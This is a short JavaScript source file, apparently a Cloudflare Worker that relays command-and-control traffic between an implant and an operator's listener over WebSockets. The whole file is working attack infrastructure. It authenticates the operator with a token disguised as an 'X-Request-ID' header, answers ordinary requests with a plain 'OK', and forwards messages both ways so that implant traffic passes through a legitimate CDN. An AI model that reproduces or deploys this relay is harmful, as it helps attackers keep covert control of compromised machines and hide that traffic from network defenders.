// Optional Cloudflare Worker relay.
//
// The shared token is a Worker secret, never source code:
//   npx wrangler secret put RELAY_TOKEN
//
// Traffic flow: implant -> HTTPS -> Cloudflare -> this Worker -> WSS -> listener.

const AUTH_HEADER = "X-Request-ID";

function constantTimeEqual(a, b) {
  if (typeof a !== "string" || typeof b !== "string") return false;
  const length = Math.max(a.length, b.length);
  let mismatch = a.length ^ b.length;
  for (let index = 0; index < length; index += 1) {
    mismatch |= (a.charCodeAt(index) || 0) ^ (b.charCodeAt(index) || 0);
  }
  return mismatch === 0;
}

let listenerWs = null;
let implantWs = null;

export default {
  async fetch(request, env) {
    const upgrade = request.headers.get("Upgrade");
    if (upgrade !== "websocket") {
      return new Response("OK", { status: 200 });
    }

    const expected = env.RELAY_TOKEN;
    if (!expected) {
      return new Response("Relay token is not configured", { status: 500 });
    }

    const url = new URL(request.url);
    const role = url.searchParams.get("r");
    const [client, server] = new WebSocketPair();

    if (role === "l") {
      const token = request.headers.get(AUTH_HEADER);
      if (!constantTimeEqual(token, expected)) {
        return new Response("Forbidden", { status: 403 });
      }
      listenerWs = server;
      server.accept();
      server.addEventListener("message", (event) => {
        if (implantWs && implantWs.readyState === 1) {
          implantWs.send(event.data);
        }
      });
      server.addEventListener("close", () => {
        listenerWs = null;
      });
      return new Response(null, { status: 101, webSocket: client });
    }

    implantWs = server;
    server.accept();
    server.addEventListener("message", (event) => {
      if (listenerWs && listenerWs.readyState === 1) {
        listenerWs.send(event.data);
      }
    });
    server.addEventListener("close", () => {
      implantWs = null;
    });
    return new Response(null, { status: 101, webSocket: client });
  },
};
